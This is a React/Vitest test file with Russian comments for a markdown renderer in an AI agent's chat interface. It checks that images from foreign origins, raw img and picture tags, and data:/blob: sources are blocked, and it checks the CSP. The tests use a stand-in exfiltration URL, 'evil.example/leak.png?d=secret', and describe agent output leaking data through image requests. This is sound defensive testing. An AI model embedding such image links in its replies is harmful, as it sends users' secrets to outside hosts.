import { readFileSync } from "node:fs";
import { resolve } from "node:path";
import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";

import { MarkdownRenderer } from "./MarkdownRenderer";

// Integration: правило картинок в markdown-ответе агента. Внешняя картинка —
// канал утечки: браузер сам запрашивает адрес, в который агент мог вписать
// данные. Рендерер пропускает только картинки со своего origin; data: и blob:
// в markdown не проходят (их оставляет только CSP — остальному интерфейсу).

const FOREIGN = "https://evil.example/leak.png?d=secret";

function renderStatic(markdown: string) {
  return render(
    <MarkdownRenderer isStreaming={false}>{markdown}</MarkdownRenderer>,
  );
}

function imgSources(container: HTMLElement): string[] {
  return Array.from(container.querySelectorAll("img")).map(
    (img) => img.getAttribute("src") ?? "",
  );
}

describe("MarkdownRenderer — картинки", () => {
  it("не превращает картинку с чужого адреса в img и показывает пометку", () => {
    const { container } = renderStatic(`![схема](${FOREIGN})`);

    expect(imgSources(container)).toEqual([]);
    expect(container.innerHTML).not.toContain("evil.example");
    expect(container.textContent).toContain("Image blocked");
  });

  it("блокирует сырой HTML-img с чужого адреса", () => {
    const { container } = renderStatic(`<img src="${FOREIGN}" alt="x">`);

    expect(imgSources(container)).toEqual([]);
    expect(container.innerHTML).not.toContain("evil.example");
  });

  it("вырезает picture и source из сырого HTML", () => {
    const { container } = renderStatic(
      `<picture><source srcset="${FOREIGN}"><img src="${window.location.origin}/own.png" alt="own"></picture>`,
    );

    expect(container.querySelector("picture")).toBeNull();
    expect(container.querySelector("source")).toBeNull();
    expect(container.innerHTML).not.toContain("evil.example");
  });

  it("оставляет картинку со своего origin", () => {
    const own = `${window.location.origin}/assets/pic.png`;
    const { container } = renderStatic(`![своя](${own})`);

    expect(imgSources(container)).toEqual([own]);
  });

  it("не пропускает data: и blob: в src картинки из markdown", () => {
    const data = "data:image/png;base64,iVBORw0KGgo=";
    const blob = `blob:${window.location.origin}/0b1f2c3d-aaaa-bbbb-cccc-000000000001`;
    const { container } = renderStatic(`![d](${data})\n\n![b](${blob})`);

    expect(imgSources(container).filter((src) => src !== "")).toEqual([]);
  });
});

describe("MarkdownRenderer — обычный markdown", () => {
  it("рендерит таблицу, ссылку и код как раньше", () => {
    const { container } = renderStatic(
      [
        "| a | b |",
        "| - | - |",
        "| 1 | 2 |",
        "",
        "[документация](https://example.com/docs)",
        "",
        "`inline`",
        "",
        "```python",
        "print(1)",
        "```",
      ].join("\n"),
    );

    expect(container.querySelector("table")).not.toBeNull();
    expect(container.textContent).toContain("документация");
    expect(container.textContent).toContain("inline");
    expect(
      container.querySelector('[data-streamdown="code-block"]'),
    ).not.toBeNull();
  });

  it("не трогает ссылки: внешний адрес остаётся в href-кнопке-ссылке", () => {
    const { container } = renderStatic("[ext](https://example.com/docs)");

    expect(container.textContent).toContain("ext");
    expect(container.textContent).not.toContain("blocked");
  });
});

describe("index.html — CSP", () => {
  it("ограничивает img-src своим адресом, data: и blob:", () => {
    const html = readFileSync(
      resolve(__dirname, "../../../index.html"),
      "utf8",
    );
    const meta = html.match(
      /<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]*)"\s*\/>/,
    );

    expect(meta?.[1]).toBe("img-src 'self' data: blob:");
  });
});
